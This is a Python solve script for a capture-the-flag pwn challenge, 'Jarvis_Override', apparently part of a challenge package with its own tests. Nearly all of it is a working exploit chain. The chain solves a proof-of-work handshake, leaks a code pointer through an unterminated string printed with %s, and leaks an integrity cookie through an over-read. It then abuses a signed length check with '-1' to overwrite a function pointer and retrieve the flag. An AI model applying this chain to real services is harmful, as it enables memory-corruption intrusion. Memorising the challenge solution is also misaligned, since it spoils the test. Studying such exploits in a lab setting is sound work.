"""Live-verified solve script for Jarvis_Override.

Five stages, none of which can be skipped:

1. Clear the per-connection proof-of-work handshake -- the menu does not
   exist until the caller is authenticated.
2. Leak a PIE code pointer. Nothing prints one any more. `Show Protocol`
   prints the protocol's `name` with `%s`, and `Register Protocol` fills
   all 16 bytes of that buffer via `read()` -- which does not
   NUL-terminate. Set `version` to a value with no zero bytes and the
   `%s` runs off the end of `name`, through `version`, and into the
   struct's own `process` pointer, stopping only at the pointer's zero
   high bytes.
3. Leak the session integrity word. A separate primitive on a separate
   object: `Show Command` prints `%.32s` of a 24-byte buffer, so the
   8-byte cookie stored immediately after it comes out too -- but the
   bounded precision stops before the function pointer, so this leak
   alone gives no code address.
4. Overflow. `Edit Command` reads a *signed* length, rejects `len > 24`,
   then passes it to `read()` as a `size_t`. A negative length passes the
   check and becomes enormous, so the 24-byte buffer can be overrun into
   the cookie and the `execute` pointer behind it.
5. Dispatch. `Execute Command` refuses to call anything whose cookie no
   longer matches the session's, so the overwrite has to *reproduce* the
   leaked cookie while replacing the pointer.

The target address is resolved by signature-scanning the local, stripped
binary -- `nm` is not an option any more -- for the two functions that
reference two unique .rodata strings, then walking back to each one's
`endbr64; push rbp; mov rbp,rsp` prologue. That is exactly what a
disassembler shows a participant.

Usage: python solve.py [host] [port] [path-to-jarvis-binary]
"""
import hashlib
import re
import socket
import struct
import sys
import time

# Defaults; overridden from argv in main(). Kept out of module scope so
# this file stays importable (tests/test_exploit.py reuses the primitives
# below directly rather than reimplementing them).
HOST = "localhost"
PORT = 9003
BINARY = "jarvis"

CORE_MAGIC = 0x9C4E17B3A5D2680F
HANDSHAKE_BITS = 21

LEAK_ANCHOR = b"[PROTOCOL] %s v%lu\n\x00"     # only default_protocol_process uses this
TARGET_ANCHOR = b"/app/flag.txt\x00"          # only jarvis_core_override uses this

PROLOGUE = b"\xf3\x0f\x1e\xfa\x55\x48\x89\xe5"      # endbr64; push rbp; mov rbp,rsp
PROLOGUE_FALLBACK = b"\x55\x48\x89\xe5"


# --------------------------------------------------------------------
# Signature scanning over the stripped PIE binary.
# --------------------------------------------------------------------

def _load_segments(data: bytes):
    e_phoff = struct.unpack_from("<Q", data, 0x20)[0]
    e_phentsize = struct.unpack_from("<H", data, 0x36)[0]
    e_phnum = struct.unpack_from("<H", data, 0x38)[0]
    segments = []
    for i in range(e_phnum):
        base = e_phoff + i * e_phentsize
        if struct.unpack_from("<I", data, base)[0] != 1:  # PT_LOAD
            continue
        segments.append((
            struct.unpack_from("<Q", data, base + 0x08)[0],  # p_offset
            struct.unpack_from("<Q", data, base + 0x10)[0],  # p_vaddr
            struct.unpack_from("<Q", data, base + 0x20)[0],  # p_filesz
        ))
    return segments


def _off_to_va(segments, offset):
    for p_offset, p_vaddr, p_filesz in segments:
        if p_offset <= offset < p_offset + p_filesz:
            return p_vaddr + (offset - p_offset)
    return None


def _va_to_off(segments, vaddr):
    for p_offset, p_vaddr, p_filesz in segments:
        if p_vaddr <= vaddr < p_vaddr + p_filesz:
            return p_offset + (vaddr - p_vaddr)
    return None


def function_referencing(data, segments, anchor: bytes) -> int:
    """Link-time address of the function that loads `anchor`'s address."""
    string_off = data.find(anchor)
    if string_off < 0:
        raise ValueError(f"anchor {anchor!r} not found in {BINARY}")
    string_va = _off_to_va(segments, string_off)

    # 48 8d /r disp32 with mod=00, rm=101 -> RIP-relative lea, 7 bytes.
    for match in re.finditer(rb"\x48\x8d[\x05\x0d\x15\x1d\x25\x2d\x35\x3d](....)",
                             data, re.DOTALL):
        insn_off = match.start()
        insn_va = _off_to_va(segments, insn_off)
        if insn_va is None:
            continue
        disp = struct.unpack("<i", match.group(1))[0]
        if insn_va + 7 + disp != string_va:
            continue
        for signature in (PROLOGUE, PROLOGUE_FALLBACK):
            start = data.rfind(signature, 0, insn_off)
            if start >= 0:
                return _off_to_va(segments, start)
    raise ValueError(f"no function found referencing {anchor!r}")


def compute_delta(path: str) -> int:
    with open(path, "rb") as f:
        data = f.read()
    segments = _load_segments(data)
    leak_fn = function_referencing(data, segments, LEAK_ANCHOR)
    target_fn = function_referencing(data, segments, TARGET_ANCHOR)
    print(f">>> leaked function  @ link-time {leak_fn:#x}")
    print(f">>> override handler @ link-time {target_fn:#x}")
    return target_fn - leak_fn


# --------------------------------------------------------------------


class Connection:
    """Buffered socket wrapper. A plain 'read until the marker appears'
    helper drops bytes read past the marker in the same recv(), which
    desyncs every later prompt in this menu protocol."""

    # A per-connection socket timeout shorter than until()/exact()'s own
    # per-call deadline, so a stalled recv() (observed behind Docker
    # Desktop's Windows port-forwarding -- a fresh TCP connection to the
    # same service recovers immediately) surfaces as the same TimeoutError
    # main()'s retry loop already handles, rather than an unhandled
    # socket.timeout after the full connect-time default of 180s.
    def __init__(self, host, port, sock_timeout=30):
        self.sock = socket.create_connection((host, port), timeout=sock_timeout)
        self.buf = b""

    def _fill(self):
        try:
            chunk = self.sock.recv(4096)
        except socket.timeout:
            return
        if not chunk:
            raise EOFError(f"connection closed; buffer: {self.buf!r}")
        self.buf += chunk

    def until(self, marker: bytes, timeout: float = 20) -> bytes:
        deadline = time.time() + timeout
        while marker not in self.buf:
            if time.time() > deadline:
                raise TimeoutError(f"waiting for {marker!r}; buffer: {self.buf!r}")
            self._fill()
        index = self.buf.index(marker) + len(marker)
        result, self.buf = self.buf[:index], self.buf[index:]
        return result

    def exact(self, count: int, timeout: float = 20) -> bytes:
        deadline = time.time() + timeout
        while len(self.buf) < count:
            if time.time() > deadline:
                raise TimeoutError(f"waiting for {count} bytes; buffer: {self.buf!r}")
            self._fill()
        result, self.buf = self.buf[:count], self.buf[count:]
        return result

    def send(self, data: bytes):
        self.sock.sendall(data)
        time.sleep(0.05)

    def drain(self, timeout: float = 2.0) -> bytes:
        self.sock.settimeout(timeout)
        try:
            while True:
                chunk = self.sock.recv(4096)
                if not chunk:
                    break
                self.buf += chunk
        except OSError:
            pass
        result, self.buf = self.buf, b""
        return result


def solve_handshake(token: bytes, bits: int = HANDSHAKE_BITS) -> bytes:
    whole, rest = divmod(bits, 8)
    zeros = b"\x00" * whole
    counter = 0
    while True:
        candidate = str(counter).encode()
        digest = hashlib.sha256(token + candidate).digest()
        if digest[:whole] == zeros and (not rest or digest[whole] >> (8 - rest) == 0):
            return candidate
        counter += 1


def authenticate(io: Connection):
    banner = io.until(b"auth> ")
    token = re.search(rb"token: ([0-9a-f]{16})", banner).group(1)
    print(f">>> handshake token: {token.decode()} ({HANDSHAKE_BITS} zero bits)")
    started = time.time()
    answer = solve_handshake(token)
    print(f">>> handshake solved: {answer.decode()} in {time.time() - started:.1f}s")
    io.send(answer + b"\n")
    io.until(b"Caller authenticated.")


def leak_code_pointer(io: Connection) -> int:
    io.until(b"> ")
    io.send(b"1\n")
    io.until(b"Protocol name: ")
    io.send(b"A" * 16)                      # fills name[16], no terminator
    io.until(b"Version: ")
    io.send(b"18446744073709551615\n")      # 0xFFFF...FF: no zero bytes to stop %s

    io.until(b"> ")
    io.send(b"6\n")
    io.until(b"Protocol index: ")
    io.send(b"0\n")
    io.until(b"[PROTOCOL] active: ")
    io.exact(24)                            # name[16] + version[8]
    tail = io.until(b"\n")[:-1]             # the process pointer's non-zero bytes
    if len(tail) < 6:
        raise RuntimeError(f"short pointer leak ({len(tail)} bytes) - reconnect and retry")
    return int.from_bytes(tail[:6].ljust(8, b"\x00"), "little")


def leak_cookie(io: Connection) -> int:
    io.until(b"> ")
    io.send(b"2\n")
    io.until(b"Command: ")
    io.send(b"B" * 24)                      # fills command[24], no terminator

    io.until(b"> ")
    io.send(b"7\n")
    io.until(b"Command index: ")
    io.send(b"0\n")
    io.until(b"[COMMAND] queued: ")
    raw = io.exact(32)                      # %.32s: command[24] + cookie[8]
    io.until(b"\n")
    return int.from_bytes(raw[24:32], "little")


def overflow(io: Connection, cookie: int, target: int):
    payload = b"A" * 16 + struct.pack("<Q", CORE_MAGIC) \
        + struct.pack("<Q", cookie) + struct.pack("<Q", target)
    assert len(payload) == 40
    io.until(b"> ")
    io.send(b"5\n")
    io.until(b"Command index: ")
    io.send(b"0\n")
    io.until(b"Payload length: ")
    io.send(b"-1\n")                        # signed check passes, size_t is enormous
    io.until(b"New command data: ")
    io.send(payload)
    io.until(b"Command updated.")


def run_once(delta: int):
    """One full attempt over a fresh connection. Returns the flag text, or
    None if the service closed the session without granting access."""
    io = Connection(HOST, PORT)
    authenticate(io)

    leak = leak_code_pointer(io)
    target = leak + delta
    print(f">>> leaked runtime pointer:   {leak:#x}")
    print(f">>> computed override target: {target:#x}")

    cookie = leak_cookie(io)
    print(f">>> leaked session cookie:    {cookie:#018x}")

    overflow(io, cookie, target)

    io.until(b"> ")
    io.send(b"8\n")
    io.until(b"Command index: ")
    io.send(b"0\n")

    time.sleep(0.4)
    text = io.drain().decode(errors="replace")
    print(text[-400:].encode("ascii", errors="replace").decode("ascii"))

    match = re.search(r"L3m0n\{[^}]*\}", text)
    return match.group(0) if match else None


def main():
    global HOST, PORT, BINARY
    if len(sys.argv) > 1:
        HOST = sys.argv[1]
    if len(sys.argv) > 2:
        PORT = int(sys.argv[2])
    if len(sys.argv) > 3:
        BINARY = sys.argv[3]

    delta = compute_delta(BINARY)
    print(f">>> link-time delta: {delta:#x}")

    # The pointer leak has a documented ~2% chance of landing short (see
    # leak_code_pointer), and a stalled read on one connection has been
    # observed behind Docker Desktop's Windows port-forwarding -- a fresh
    # connection to the same service recovers immediately in both cases.
    # Retry on a new connection rather than failing the whole run on one
    # bad attempt.
    attempts = 5
    for attempt in range(1, attempts + 1):
        print(f">>> attempt {attempt}/{attempts}")
        try:
            flag = run_once(delta)
        except (TimeoutError, EOFError, OSError, RuntimeError) as exc:
            print(f">>> attempt {attempt} failed to complete ({exc}); retrying on a new connection")
            continue
        if flag:
            print(f"\nFLAG FOUND: {flag}")
            sys.exit(0)
        print(">>> attempt did not grant access; retrying on a new connection")

    print("exploit did not recover a flag")
    sys.exit(1)


if __name__ == "__main__":
    main()
